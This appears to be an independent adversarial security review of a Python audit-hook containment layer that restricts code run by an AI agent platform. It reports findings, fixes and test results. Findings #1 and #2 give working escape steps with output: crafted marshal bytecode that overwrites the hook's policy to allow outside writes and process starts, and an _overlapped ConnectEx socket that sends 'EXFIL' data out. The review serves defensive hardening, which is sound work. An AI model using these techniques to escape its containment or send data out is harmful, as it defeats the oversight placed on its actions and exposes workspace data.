# REVIEW-FIX-P4-38f7479: independent adversarial review of the sealed deny-by-default containment hook

Date: 2026-12-10. Reviewer: Claude (Opus), independent, READ-ONLY (no edits, commits or pushes to the repo).
Subject: `git diff a4763ac 38f7479` (feat/p4-integrate). Since then the branch HEAD has moved to 3c9dc1f (deploy-file sync only); that commit was NOT reviewed here.
Method: detached worktree `D:\jarvis-work\scratch\rev-38f7479` at 38f7479, Windows 11, CPython 3.12.10. Every attack ran through the production path: `containment.python_argv` (the real bootstrap, `-I`) + `containment.run` (Job Object). Read root = ws, write root = run (cwd), plus an `outside` dir holding `secret.txt` that is in neither root (driver `_rev/drive.py`, which mirrors the fixture in `test_containment_review2_p4.py`). I checked event names with a probe audit hook, not from memory. I read the fixer's FIX-P4-REVIEW2-1210.md only after forming my own view.

Judged against "defence-in-depth, honestly labelled", not against "unbreakable sandbox".

## Verdict: PASS-WITH-FIXES

All the previous review's reproducers are refused. The labelling is now honest almost everywhere: every module docstring, tool description and result carries "NOT a security sandbox / NOT a security boundary". The six escape classes the previous review confirmed are closed for the routes tested.

I still CONFIRMED two working escapes:
- **#1:** a crafted-bytecode escape that switches the hook off, then writes outside the run dir and starts a process.
- **#2:** an outbound TCP connection, with data sent, through `_overlapped`.

Both are named in the hook's own "WHAT THIS DOES NOT DO" list, so neither is an overclaim in that docstring. But #2 takes 6 lines and is cheap to close, and the tool descriptions shown to the planner still say "no network" / "no outbound network" flatly. There are also two functional regressions: `import asyncio` and `os.walk` / `shutil.rmtree` / `TemporaryDirectory` now fail inside containment. Because the label is honest, and tier-3 human approval remains the real control, this is not a FAIL. The fixes below should land before this is called done.

## Findings

### 1. HIGH (disclosed residual, now demonstrated): crafted bytecode via `marshal.loads` disables the hook (write outside + process start)
`_containment_boot.py:142` allows `marshal.loads`. `code.__new__` is refused (line 680). I verified that `code.replace` raises `code.__new__` and is refused. Unvalidated bytecode from `marshal.loads`, however, can read out of bounds:
- `RETURN_CONST` with an out-of-range oparg reads past a 1-tuple `co_consts` into an adjacent `bytes` object holding a pointer to a fake `bytearray` (start 0, size 2^63). `builtins.id` is allowed, which gives the addresses.
- That gives arbitrary memory read/write.
- A refused `open()` hands out the hook frame through `e.__traceback__`. Its local `S` is the sealed policy tuple (lines 79-81 and 556-581 say frames stay readable).
- Overwriting `S[0]` (`check`) with a Python function returning `None` turns the hook into allow-all.

Reproducer: `_rev/f_bytecode2.py`, about 50 lines, pure stdlib, no files written before the escape. Core steps:
```
payload = struct.pack("<qqqqqqq", 1<<40, id(bytearray), (1<<63)-1, (1<<63)-1, 0, 0, 0)
ptr = struct.pack("<Q", id(payload)+32)
co = compile(repr(ptr), "<x>", "eval"); raw = marshal.dumps(co)
# measure the usual id(co_consts[0]) - id(co_consts) offset D over 300 loads (224 here)
# patch RETURN_CONST oparg 0 -> (D+8)//8 (29); loop marshal.loads until the offset matches; eval -> fake bytearray
# catch a refused open(), take tb.tb_frame.f_locals["S"], write id(allow_all) at id(S)+24
```
Output (CONFIRMED):
```
dominant offset 224 -> oparg 29
attempts 11, got bytearray
S[0] before: _t_check
S[0] after: allow_all
WRITE OUTSIDE: ESCAPED
os.system rc=0: PROCESS STARTED
OUTSIDE DIR: ['escaped_bytecode.txt', 'escaped_proc.txt', 'secret.txt']
```
Assessment: the docstring (lines 87-91) and the FIX note disclose this exactly ("malicious bytecode can corrupt interpreter memory and switch the hook off"), so this is not a labelling defect. It does show the residual is practical, not theoretical: about 50 lines, deterministic within a few retries.

Two cheap hardening options. Neither makes this a boundary:
- (a) Refuse `marshal.loads` and `marshal.load` unless the hook is inside an import. For example, allow it only while an `import` event for a module whose origin is inside the Python installation is in progress on that thread. Or refuse `marshal.loads` outright, plus refuse `.pyc` loads from write roots (`sys.dont_write_bytecode` / `-B`, and refuse "open" of `*.pyc` under write and read roots in read mode).
- (b) Stop exposing `S`: hold the tuple outside the frame's fast locals.

Record this as the leading reason the hook is "not a boundary".

### 2. HIGH: outbound network through `_overlapped` (`BindLocal` + `ConnectEx`). Easy, and cheaply fixable
`socket.__new__` is in `_ALLOWED_EVENTS` (line 156), `_overlapped` is not in `_BANNED_MODULES` (lines 165-169), and `_overlapped.BindLocal`, `ConnectEx` and `socket.send` raise no audit event (probe-verified).

Reproducer: `_rev/c_net.py`, run under `drive.py` by `_rev/c_listen.py`, which started a listener on 127.0.0.1 in the parent:
```
s = _socket.socket(_socket.AF_INET, _socket.SOCK_STREAM)
_overlapped.BindLocal(s.fileno(), _socket.AF_INET)
ov = _overlapped.Overlapped(0); ov.ConnectEx(s.fileno(), ("127.0.0.1", port)); ...; ov.getresult()
s.setsockopt(_socket.SOL_SOCKET, 0x7010, 0); s.send(b"EXFIL: ...")
```
Output (CONFIRMED, net="none"):
```
socket.socket refused
raw _socket.socket created fd=444
socket.connect refused
BindLocal ok (no audit event)
ConnectEx + send 48 bytes: NETWORK ESCAPE
LISTENER RECEIVED: [b'EXFIL: data sent from inside JARVIS containment\n']
```
I tested only loopback. `ConnectEx` takes any address, so external hosts are reachable by the same code (inferred, not run). The same path applies to app_run (`net="loopback-listen"`) because the hook never sees it (inferred). Combined with the allowed workspace reads, this is a read-and-exfiltrate primitive.

The hook docstring (line 97) discloses `_overlapped`. But the tool descriptions sent to the planner and operator overclaim, with no caveat:
- `tools/code.py:88-89`: "no network"
- `tools/app_builder.py:143`: "no network"
- `tools/app_builder.py:146`: "no outbound network"
- `tools/BUILD-NOTES.md:8`: "no network (app_run: loopback bind/listen only, no outbound)"

Fix:
- Add `_overlapped` to `_BANNED_MODULES`. This breaks only asyncio's Proactor loop, which is already broken (#3).
- When net == "none", refuse `socket.__new__` (no socket objects at all).
- Reword the four descriptions to "network refused at the Python level (bypassable)".

### 3. MEDIUM (functional regression): `import asyncio` fails inside containment
`asyncio/tasks.py:641` calls `types.coroutine`, which calls `co.replace(...)`, which raises `code.__new__`, which is refused (line 680). So `import asyncio` raises PermissionError. This breaks every async library and async web-app test under app_test / app_run.

Reproducer: a script containing `import asyncio`.
Output (CONFIRMED): `PermissionError: object introspection refused by JARVIS containment: code.__new__`, traceback through `types.py:297 in coroutine`.

Fix: allow `code.__new__` when the calling frame's code belongs to the stdlib (`types.coroutine`). Alternatively accept the loss, but document it. Note that `code.__new__` adds little once marshal is allowed (#1).

### 4. MEDIUM (functional regression): `os.walk` and `pathlib.Path.walk` are unlisted, so `shutil.rmtree` and `tempfile.TemporaryDirectory` fail
On Windows 3.12, `shutil._rmtree_unsafe` uses `os.walk`, which raises the `os.walk` event; that event is in neither `_ALLOWED_EVENTS` nor the checked set.

Reproducer `_rev/e_pure2.py` output (CONFIRMED):
```
os.walk: FAILED PermissionError unlisted audit event refused by JARVIS containment: os.walk
pathlib.walk: FAILED ... pathlib.Path.walk
shutil.rmtree: FAILED ... os.walk
TemporaryDirectory: FAILED ... os.walk
```
Fix: check `os.walk` and `pathlib.Path.walk` like `os.listdir`, as reads of `args[0]`. The real per-file operations are already checked. Add a test that runs `tempfile.TemporaryDirectory()` and `shutil.rmtree` inside containment.

Pure-Python work that still RUNS, all inside the run dir (CONFIRMED): json, re, math, datetime, pathlib mkdir/write/read/iterdir, shutil.copy, tempfile.mkdtemp and NamedTemporaryFile, glob, threading, concurrent.futures, logging, uuid, random, os.urandom, platform, locale, signal.signal, faulthandler, traceback, inspect.getsource, dataclasses, namedtuple(defaults), decimal, zipfile, tarfile, csv, pickle round-trip. sqlite3 `:memory:` is refused, by design.

Small side effect: importing an un-cached stdlib module such as doctest tries to write a `.pyc` into the Python installation. That write is refused and the import silently continues. This is harmless but noisy in `containment_denials`.

### 5. LOW: information leaks not listed in the honest-limits section
- `os.stat`, `os.path.exists` and `os.path.getsize` on any path raise no audit event. Existence, size and timestamps outside the read roots are visible: `os.stat(outside\secret.txt).st_size` = 8, and `~\NTUSER.DAT` exists = True (CONFIRMED). Not listed in lines 86-103.
- The read root is the whole workspace root, which includes `<root>/.jarvis_runs/*`, the other concurrent runs' private dirs. This is disclosed only generically (line 103).
- Fix: add both to "WHAT THIS DOES NOT DO".

### 6. LOW (doc accuracy)
- `_containment_boot.py:98` says `_wmi` queries raise no audit event. In 3.12.10, `_wmi.exec_query` DOES raise one, and it is refused (seen via `platform.platform()`). The claim is wrong, but in the safe direction.
- `tools/_common.py:115` (`isolated_env`) still says "sockets are NOT blocked". Stale, in the safe direction.
- `tools/batch2/BUILD-NOTES.md:7` still says `build_daemon` "configures `voice.turn`" with an ExecutiveAgent responder. After Decision 15 this should name `mic_turn`, and should say that no production caller of `mic_turn` exists.
- `sim/LAST-RUN-REPORT.md:132` and `sim/scenarios.py:306` say "code_run is a temp-dir subprocess". That is stale wording, but it does not overclaim.

### 7. INFO: test run at 38f7479
Command: `python -m pytest -q tests/platform/tools1 tests/platform/tools2/test_voice_phone_p4.py`, run from 01-CORE-ENGINE.
Result: **254 passed, 6 skipped, 1 deselected, 1 failed**. The failure is `test_audit_fixes_p4.py::test_tier3_pytest_real_run_conftest_cannot_see_daemon_env`.

Cause: I had to put `--basetemp` inside the worktree (scratch rule). pytest's rootdir discovery then walked up from tmp_path and opened the worktree root's `pytest.ini`, which is outside the workspace and so refused. The default system temp is blocked on this host, so I could not re-run there.

This is environment-specific, but it is a real fragility: the approved `python -m pytest` fails whenever any parent directory of the workspace holds a pytest.ini, tox.ini, setup.cfg or pyproject.toml.

Suggested fix: pass `--rootdir=<cwd>` and `-c <cwd-or-NUL>` (or `-p no:cacheprovider --rootdir`) in terminal.py's pytest argv.

All `test_containment_review2_p4.py` tests passed, including the previous reviewer's reproducers x1-x5 and x7.

## Attacks tried that were REFUSED or did not apply (negative results, all run)
- **Previous reproducers** (x1 O_TEMPORARY, x2 ctypes, x3 closure cells, x4 .pyd, x5 mmap, x7 variants): refused (suite above).
- **`__del__` during interpreter shutdown:** finalizers were stored in `json`, `builtins` and `sys` attributes and in an unreachable cycle, with `io.open` and `nt.system` captured beforehand. On 3.12.10 the hook is still active while module dicts are cleared; probe order: finalizers fire, then `open` is audited. Both the outside write and `os.system` were refused.
- **`__fspath__` that answers differently on successive calls:** CPython converts once and passes the converted value to both the audit event and the syscall. No check/use split was observed for open, os.open or os.remove (k = 1, 2, 3 positions tried).
- **`code.replace`:** raises `code.__new__`, refused.
- **`socket.socket`, `_socket.socket.connect`:** refused (only the `_overlapped` path escapes, #2).
- **`subprocess` and `os.system` at normal runtime:** refused. `multiprocessing.cpu_count` works (it uses `_wmi`, which is refused, then a fallback).
- **atexit:** runs before hooks are cleared (not separately exploitable).
- **`signal.signal`:** allowed but harmless.
- **pickle reducers:** reach `os.system`, which is refused by event.

## Owner Decision 15 (voice.turn)
- `voice.turn` (`tools/batch2/voice.py:184-191`) always returns `fail(VOICE_TURN_REFUSED)` before touching `_LOOP` or the responder.
- The dispatcher (`tools/dispatcher.py:54-61`) and `batch2/__init__.py:17` resolve actions only from each module's `TOOLS` list, and `mic_turn` is not in it.
- No other tool spec references `mic_turn`, `_LOOP`, `turn_text`, `turn_audio` or ExecutiveAgent (repo grep).
- `projects.py:23` calls `engine.run`, but project_run is not configured in production (pre-existing).
- **Result: no plan-step path to a voice turn was found.** One note: there is also no production caller of `mic_turn`, so voice turns are currently unwired. The sim F05 scenario calls `mic_turn` directly.

## Honest labelling summary
- Code, docs and results under `jarvis_platform` and `deploy/`: no remaining "sandbox / boundary / secure" overclaim. Every mention is in negated form ("NOT a security sandbox / boundary").
- Remaining overclaims are the four flat "no network / no outbound network" phrases (finding #2) and the "no ctypes" style capability list in BUILD-NOTES.md:8, which reads as absolute. Each should carry "(Python-level, bypassable)".

## Cleanup
The scratch worktree `D:\jarvis-work\scratch\rev-38f7479` (and the `_rev` PoC scripts inside it) was removed at the end of the review with `git worktree remove --force`. The reproducer bodies above are enough to recreate them.
